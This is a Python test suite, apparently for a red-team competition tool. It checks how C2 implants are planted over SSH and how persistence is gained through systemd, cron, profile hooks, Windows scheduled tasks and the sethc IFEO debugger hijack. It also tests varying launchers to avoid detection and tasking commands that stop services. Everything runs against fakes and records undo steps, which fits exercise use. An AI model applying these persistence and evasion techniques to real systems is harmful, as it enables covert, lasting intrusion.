import json
import shutil
from pathlib import Path

import pytest

from tests.helpers import FakeSSH, base_cfg, make_ctx
from tlaloc.c2 import FakeSliver
from tlaloc.c2.implant import (WINDOWS_LAUNCHERS, WINDOWS_MECHANISMS,
                               Planter, load_manifest, payload_file)
from tlaloc.errors import C2Error


FIXTURE = Path(__file__).parent / "fixtures" / "comp-min"
INTEL_FILES = ("teams.json", "boxes.json", "users.json", "box_services.json",
               "box_vulns.json", "nakon-config.json", ".deploy_state.json")


def _manifest(tmp_path, box_id="web01-1"):
    # The gate's scope comes from intel, so the fixture's team files travel with the manifest (fail closed).
    for name in INTEL_FILES:
        shutil.copy(FIXTURE / name, tmp_path / name)
    payload_dir = tmp_path / "red" / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    payload = payload_dir / f"{box_id}.bin"
    payload.write_bytes(b"\x7fELF fake")
    manifest = {"comp": "comp-x", "operation": "comp-x", "transports": ["http"],
                "boxes": {box_id: {"uuid": "u-1", "file": f"{box_id}.bin",
                                   "os": "linux", "agent": "poseidon",
                                   "transport": "http"}}}
    (payload_dir / "manifest.json").write_text(json.dumps(manifest))
    return manifest


def test_manifest_is_loaded_and_payload_located(tmp_path):
    manifest = _manifest(tmp_path)
    loaded = load_manifest(tmp_path)
    assert loaded["boxes"]["web01-1"]["uuid"] == "u-1"
    assert payload_file(tmp_path, loaded["boxes"]["web01-1"]).exists()
    assert payload_file(tmp_path, {"file": "nope.bin"}) is None


def test_planter_installs_and_reports_the_callback(tmp_path):
    _manifest(tmp_path)
    ssh = FakeSSH()
    ssh.on("is-active", rc=0, out="active")
    ctx = make_ctx(tmp_path / "state", ssh=ssh)
    ctx.world.add_foothold("192.168.1.10", "ubuntu", "boxpw-1", "root")
    ctx.c2 = FakeSliver({"web01-1": {"seen_at": ctx.now(), "agent": "poseidon",
                                     "external_id": "7"}})
    planter = Planter(ctx, comp_dir=tmp_path)
    info = planter.plant("192.168.1.10", "web01-1", wait_sec=0)
    assert info["ok"] is True and info["callback_seen"] is True
    assert any("systemctl enable" in (call["cmd"] or "") for call in ssh.calls)
    assert ctx.world.callback_age("web01-1") is not None


def test_planter_records_the_install_even_without_a_callback(tmp_path):
    _manifest(tmp_path)
    ssh = FakeSSH()
    ssh.on("is-active", rc=0, out="active")
    ctx = make_ctx(tmp_path / "state", ssh=ssh)
    ctx.world.add_foothold("192.168.1.10", "ubuntu", "boxpw-1", "root")
    ctx.c2 = FakeSliver({})
    planter = Planter(ctx, comp_dir=tmp_path)
    info = planter.plant("192.168.1.10", "web01-1", wait_sec=0)
    assert info["ok"] is True and info["callback_seen"] is False
    assert "no callback" in json.dumps(info) or info["callback_seen"] is False


def test_planter_uses_an_escape_label_and_never_sudo(tmp_path):
    _manifest(tmp_path)
    ssh = FakeSSH().on("is-active", rc=0, out="active")
    ctx = make_ctx(tmp_path / "state", ssh=ssh, comp_dir=tmp_path)
    ctx.world.add_foothold("192.168.1.10", "ubuntu", "boxpw-1", "user")
    ctx.world.elevate_foothold("192.168.1.10", "escape:/usr/bin/bash -p -c")
    ctx.c2 = FakeSliver({"web01-1": {"seen_at": ctx.now(), "agent": "poseidon"}})
    from tlaloc.effects import execute
    result = execute("implant_channel", {"ip": "192.168.1.10", "box_id": "web01-1"},
                     ctx)
    assert result.ok is True, result.detail
    assert not ssh.sent("sudo -n")
    assert any(c.startswith("/usr/bin/bash -p -c 'mkdir -p /usr/local/lib/")
               for c in ssh.sent("mkdir -p /usr/local/lib/")), ssh.calls
    assert not ssh.sent("EOF"), "the unit must be staged, not heredoc'd"
    assert any(call.get("kind") == "sftp_put"
               and call["cmd"].endswith(".service") for call in ssh.calls)
    assert ctx.world.artifacts()[0]["kind"] == "c2-implant"


def test_planter_keeps_the_sudo_label(tmp_path):
    _manifest(tmp_path)
    ssh = FakeSSH().on("is-active", rc=0, out="active")
    ctx = make_ctx(tmp_path / "state", ssh=ssh)
    ctx.world.add_foothold("192.168.1.10", "ubuntu", "boxpw-1", "user")
    ctx.world.elevate_foothold("192.168.1.10", "sudo")
    info = Planter(ctx, comp_dir=tmp_path).plant("192.168.1.10", "web01-1",
                                                 wait_sec=0)
    assert info["ok"] is True, info
    assert len(ssh.sent("sudo -n")) >= 6, ssh.calls
    assert not ssh.sent("sudo -n systemctl is-active"), "the final check stays plain"


def test_planter_installs_from_a_root_foothold_without_sudo(tmp_path):
    _manifest(tmp_path)
    ssh = FakeSSH().on("is-active", rc=0, out="active")
    ctx = make_ctx(tmp_path / "state", ssh=ssh)
    ctx.world.add_foothold("192.168.1.10", "ubuntu", "boxpw-1", "root")
    info = Planter(ctx, comp_dir=tmp_path).plant("192.168.1.10", "web01-1",
                                                 wait_sec=0)
    assert info["ok"] is True, info
    assert not ssh.sent("sudo")
    assert any(c.startswith("mkdir -p /usr/local/lib/")
               for c in ssh.sent("mkdir -p /usr/local/lib/"))


def test_a_failed_install_step_names_the_label_and_path(tmp_path):
    _manifest(tmp_path)
    ssh = FakeSSH().on("mkdir -p /usr/local/lib/", rc=1,
                       err="sudo: a password is required")
    ctx = make_ctx(tmp_path / "state", ssh=ssh)
    ctx.world.add_foothold("192.168.1.10", "ubuntu", "boxpw-1", "user")
    ctx.world.elevate_foothold("192.168.1.10", "sudo")
    info = Planter(ctx, comp_dir=tmp_path).plant("192.168.1.10", "web01-1",
                                                 wait_sec=0)
    assert info["ok"] is False
    assert "sudo" in info["detail"] and "/usr/local/lib/" in info["detail"], info


def test_planter_refuses_without_a_manifest_entry(tmp_path):
    _manifest(tmp_path)
    ctx = make_ctx(tmp_path / "state")
    ctx.c2 = FakeSliver({})
    planter = Planter(ctx, comp_dir=tmp_path)
    info = planter.plant("192.168.1.11", "db01-1", wait_sec=0)
    assert info["ok"] is False and "manifest" in info["detail"]


def test_implant_channel_effect_needs_the_callback_to_succeed(tmp_path):
    _manifest(tmp_path)
    ssh = FakeSSH().on("is-active", rc=0, out="active").on(
        "journalctl", rc=0, out="error client.Do: Post \"http://http://10.0.0.1:80/data\": invalid URL")
    # box_id is named explicitly: the manifest's keys are comp-prep's, not something the agent may guess
    ctx = make_ctx(tmp_path / "state", ssh=ssh, comp_dir=tmp_path)
    ctx.world.add_foothold("192.168.1.10", "ubuntu", "boxpw-1", "root")
    ctx.c2 = FakeSliver({})
    from tlaloc.effects import execute
    result = execute("implant_channel", {"ip": "192.168.1.10", "box_id": "web01-1"},
                     ctx)
    assert result.ok is False
    assert "no callback" in result.detail
    assert "agent log" in result.detail and "client.Do" in result.detail, \
        "the payload's own connect error must ride the record"
    assert ctx.world.artifacts()[0]["kind"] == "c2-implant", \
        "the install is recorded even when the channel never checked in"


def test_a_full_spread_reports_the_journal_of_every_silent_transport(tmp_path):
    for name in INTEL_FILES:
        shutil.copy(FIXTURE / name, tmp_path / name)
    payload_dir = tmp_path / "red" / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    boxes = {}
    for transport in ("mtls", "https"):
        f = f"web01-1-{transport}.bin"
        (payload_dir / f).write_bytes(b"\x7fELF fake")
        boxes[f"web01-1:{transport}"] = {"uuid": f"u-{transport}", "file": f, "os": "linux",
                                         "agent": "poseidon", "transport": transport}
    (payload_dir / "manifest.json").write_text(json.dumps(
        {"comp": "comp-x", "operation": "comp-x", "transports": ["mtls", "https"],
         "boxes": boxes}))
    ssh = (FakeSSH().on("is-active", rc=0, out="active")
           .on("journalctl", rc=0, out="error client.Do: dial tcp: refused"))
    ctx = make_ctx(tmp_path / "state", ssh=ssh, comp_dir=tmp_path)
    ctx.cfg["c2"]["implant_spread"] = "full"
    ctx.world.add_foothold("192.168.1.10", "ubuntu", "boxpw-1", "root")
    ctx.c2 = FakeSliver({})
    from tlaloc.effects import execute
    result = execute("implant_channel", {"ip": "192.168.1.10", "box_id": "web01-1"}, ctx)
    assert result.ok is False
    for transport in ("mtls", "https"):
        assert f"{transport}: " in result.detail, result.detail

def test_task_channel_attributes_an_impact_only_when_classified(tmp_path):
    ssh = FakeSSH()
    ctx = make_ctx(tmp_path / "state", ssh=ssh)
    ctx.c2 = FakeSliver({"web01-1": {"seen_at": ctx.now(), "agent": "poseidon"}})
    from tlaloc.effects import execute
    result = execute("task_channel", {"ip": "192.168.1.10",
                                      "command": "systemctl stop nginx",
                                      "service": "nginx"}, ctx)
    assert result.ok
    assert ctx.world.impacts() == []
    assert ctx.c2.tasks and ctx.c2.tasks[0]["command"] == "systemctl stop nginx"


def test_task_channel_rejects_a_box_with_no_live_channel(tmp_path):
    ctx = make_ctx(tmp_path / "state")
    ctx.c2 = FakeSliver({"web01-1": {"seen_at": ctx.now() - 9999, "agent": "poseidon"}})
    from tlaloc.effects import execute
    result = execute("task_channel", {"ip": "192.168.1.10", "command": "id"}, ctx)
    assert result.ok is False and "live callback" in result.detail


class StubDecider:
    def __init__(self, intent="takedown", source="clef", prob=0.92):
        self.intent, self.source, self.prob = intent, source, prob

    def classify_command(self, command, os_name="linux"):
        from tlaloc.decide import Decision
        return Decision("command_intent", self.intent,
                        probabilities={self.intent: self.prob}, top_prob=self.prob,
                        source=self.source)


def test_task_channel_records_the_undo_for_a_tasked_command(tmp_path):
    ctx = make_ctx(tmp_path / "state")
    ctx.c2 = FakeSliver({"web01-1": {"seen_at": ctx.now(), "agent": "poseidon"}})
    from tlaloc.effects import execute
    result = execute("task_channel", {"ip": "192.168.1.10",
                                      "command": "mv /var/www/html/index.html /tmp/x"}, ctx)
    assert result.ok
    table = ctx.world.restore_table()
    assert len(table) == 1, "the restore table must not lose a C2-tasked mutation"
    assert table[0]["effect"] == "task_channel"
    assert any("mv /var/www/html/index.html /tmp/x" in str(step)
               for step in table[0]["recipe"])


def test_task_channel_undo_names_the_service_it_took_down(tmp_path):
    ctx = make_ctx(tmp_path / "state")
    ctx.c2 = FakeSliver({"web01-1": {"seen_at": ctx.now(), "agent": "poseidon"}})
    ctx.decider = StubDecider(intent="takedown")
    from tlaloc.effects import execute
    result = execute("task_channel", {"ip": "192.168.1.10",
                                      "command": "systemctl stop nginx",
                                      "service": "nginx"}, ctx)
    assert result.ok and result.impact["service"] == "nginx"
    assert ctx.world.restore_table()[0]["recipe"][0] == "systemctl start nginx.service"
    assert ctx.world.restore_table()[0].get("secrets") is None


# ok=False with the box touched must still record — a record gated on proof would lose it
def test_a_task_that_ran_but_failed_still_records_its_undo(tmp_path):
    class FailingC2(FakeSliver):
        def task(self, box_id, command, timeout=120):
            return {"ok": False, "detail": "task error", "output": "",
                    "task_id": 77}

    ctx = make_ctx(tmp_path / "state")
    ctx.c2 = FailingC2({"web01-1": {"seen_at": ctx.now(), "agent": "poseidon"}})
    from tlaloc.effects import execute
    result = execute("task_channel", {"ip": "192.168.1.10",
                                      "command": "systemctl stop nginx",
                                      "service": "nginx"}, ctx)
    assert result.ok is False
    table = ctx.world.restore_table()
    assert len(table) == 1 and table[0]["recipe"][0] == "systemctl start nginx.service"


def test_a_composite_manifest_key_is_found_by_box():
    from tlaloc.c2.implant import manifest_entry
    entry = {"uuid": "u-1", "file": "web01-1.bin", "transport": "http"}
    manifest = {"boxes": {"web01-1:http": entry, "web01-1:webhook": dict(entry, uuid="u-2")}}
    assert manifest_entry(manifest, "web01-1")["uuid"] == "u-1"
    assert manifest_entry(manifest, "web01-1", "http")["uuid"] == "u-1"
    assert manifest_entry(manifest, "web01-1", "webhook")["uuid"] == "u-2"
    assert manifest_entry(manifest, "web01-1", "smb")["uuid"] == "u-1"
    assert manifest_entry(manifest, "db01-1") is None


def test_the_plant_rides_the_escalated_foothold_when_sudo_is_broken(tmp_path):
    _manifest(tmp_path)
    ssh = FakeSSH().on("is-active", rc=0, out="active")
    ctx = make_ctx(tmp_path / "state", ssh=ssh)
    ctx.world.add_foothold("192.168.1.10", "ubuntu", "boxpw-1", "user",
                           escalation="escape:/tmp/.x")
    ctx.c2 = FakeSliver({})
    planter = Planter(ctx, comp_dir=tmp_path)
    info = planter.plant("192.168.1.10", "web01-1", wait_sec=0)
    assert info["ok"] is True
    install = [c["cmd"] or "" for c in ssh.calls if "systemctl enable" in (c["cmd"] or "")]
    assert install, "the unit install ran"
    assert "/tmp/.x" in install[0] and "sudo -n" not in install[0]


# One fixed launcher is a one-look IOC; each plant draws diverse surfaces and the undo covers every one
def test_the_windows_plant_varies_its_persistence_surfaces(tmp_path):
    _manifest(tmp_path)
    out = ("SUCCESS: The scheduled task \"X\" has successfully been created.\r\n")
    ssh = FakeSSH().on("schtasks /Create", rc=0, out=out)
    ssh.on("tasklist", rc=0, out="web01-1.exe  1234  Console  1  10,000 K\r\n")
    ctx = make_ctx(tmp_path / "state", ssh=ssh)
    ctx.world.add_foothold("192.168.1.20", "Administrator", "pw", "admin", windows=True)
    planter = Planter(ctx, comp_dir=tmp_path)
    payload = tmp_path / "dc01.bin"
    payload.write_bytes(b"MZ fake")

    seen = set()
    for seed in range(12):
        ctx.rng.seed(seed)
        info = planter._install_windows("192.168.1.20", "web01-1", payload, "http")
        assert info["ok"] is True, info["detail"]
        mechs = info["mechanisms"]
        assert mechs[0] in WINDOWS_LAUNCHERS
        assert len(mechs) >= 2, "a plant carries a redundant surface too"
        assert all(m in WINDOWS_MECHANISMS for m in mechs)
        assert len(info["undo"]) >= len(mechs), "every surface has an undo"
        assert len(set(mechs)) == len(mechs), mechs
        seen.add(tuple(mechs))

    launchers = {ms[0] for ms in seen}
    assert len(launchers) >= 3, f"launchers stay diverse across plants: {launchers}"
    assert len(seen) >= 3


def test_the_linux_plant_adds_a_surface_beyond_the_unit(tmp_path):
    _manifest(tmp_path)
    payload = tmp_path / "web01-1.bin"
    payload.write_bytes(b"\x7fELF fake")
    ssh = FakeSSH().on("is-active", rc=0, out="active")
    ctx = make_ctx(tmp_path / "state", ssh=ssh)
    ctx.world.add_foothold("192.168.1.10", "ubuntu", "boxpw-1", "root")
    planter = Planter(ctx, comp_dir=tmp_path)

    seen = set()
    for seed in range(8):
        ctx.rng.seed(seed)
        info = planter._install_linux("192.168.1.10", "web01-1", payload, "http")
        assert info["ok"] is True, info
        assert len(info["mechanisms"]) >= 2, info
        extra = [p for p in info["paths"]
                 if "/etc/cron.d/" in p or "/etc/profile.d/" in p]
        assert extra, info
        assert any(extra[0] in u for u in info["undo"]), info
        seen.update(info["mechanisms"])
    assert {"systemd", "cron_watch", "profile_hook"} <= seen, seen


# A bare /TR starts another copy per re-plant; the stub checks for the image first so surfaces coalesce on one process
def test_task_persistence_launches_through_a_single_instance_stub(tmp_path):
    import base64
    _manifest(tmp_path)
    payload = tmp_path / "dc01.bin"
    payload.write_bytes(b"MZ")
    ssh = FakeSSH().on("schtasks /Create", rc=0, out="SUCCESS")
    ssh.on("tasklist", rc=0, out="dc01-1.exe  1234  Services  0  10,000 K")
    ctx = make_ctx(tmp_path / "state", ssh=ssh)
    ctx.world.add_foothold("192.168.1.20", "Administrator", "pw", "admin", windows=True)
    planter = Planter(ctx, comp_dir=tmp_path)

    info = None
    for seed in range(12):
        ctx.rng.seed(seed)
        info = planter._install_windows("192.168.1.20", "dc01-1", payload, "http")
        if any(m.startswith("task_") for m in info["mechanisms"]):
            break
    else:
        raise AssertionError("no seed drew a task launcher")

    created = [c["cmd"] for c in ssh.calls if "schtasks /Create" in (c["cmd"] or "")]
    assert created and '/TR "cmd /c' in created[-1]
    decoded = [base64.b64decode(c["cmd"].split("-EncodedCommand ")[1].strip())
               .decode("utf-16-le")
               for c in ssh.calls if "-EncodedCommand" in (c["cmd"] or "")]
    assert any("-run.cmd" in d and "tasklist" in d for d in decoded), "stub written"
    assert any("-run.cmd" in u for u in info["undo"]), info["undo"]


# IFEO stays a registry write (Debugger value), never a copied/replaced sethc.exe file.
def test_the_sethc_ifeo_change_is_a_registry_write_not_a_file_swap(tmp_path):
    import base64
    _manifest(tmp_path)
    payload = tmp_path / "dc01.bin"
    payload.write_bytes(b"MZ")
    ssh = FakeSSH().on("tasklist", rc=0, out="")
    ctx = make_ctx(tmp_path / "state", ssh=ssh)
    ctx.cfg["c2"]["implant_spread"] = "full"
    ctx.world.add_foothold("192.168.1.20", "Administrator", "pw", "admin", windows=True)
    Planter(ctx, comp_dir=tmp_path)._install_windows("192.168.1.20", "dc01-1",
                                                     payload, "http")
    bodies = [base64.b64decode(c["cmd"].split("-EncodedCommand ")[1].strip())
              .decode("utf-16-le")
              for c in ssh.calls if "-EncodedCommand" in (c["cmd"] or "")]
    assert any("Image File Execution Options\\sethc.exe" in body and "Debugger" in body
               for body in bodies), "IFEO must be set in the registry"
    assert not any("sethc.exe" in body and "Copy-Item" in body for body in bodies)


# Children of an OpenSSH session are killed with it, so the start goes through Win32_Process.Create
def test_the_immediate_start_is_detached_from_the_ssh_session(tmp_path):
    import base64
    _manifest(tmp_path)
    payload = tmp_path / "dc01.bin"
    payload.write_bytes(b"MZ")
    ssh = FakeSSH().on(
        "tasklist", rc=0,
        out="INFO: No tasks are running which match the specified criteria.")
    ctx = make_ctx(tmp_path / "state", ssh=ssh)
    ctx.world.add_foothold("192.168.1.20", "Administrator", "pw", "admin", windows=True)
    Planter(ctx, comp_dir=tmp_path)._install_windows("192.168.1.20", "dc01-1",
                                                     payload, "http")
    bodies = [base64.b64decode(c["cmd"].split("-EncodedCommand ")[1].strip())
              .decode("utf-16-le")
              for c in ssh.calls if "-EncodedCommand" in (c["cmd"] or "")]
    assert any("Win32_Process" in d and "Create" in d for d in bodies), \
        "the one-shot start should spawn under the WMI service, not the ssh session"
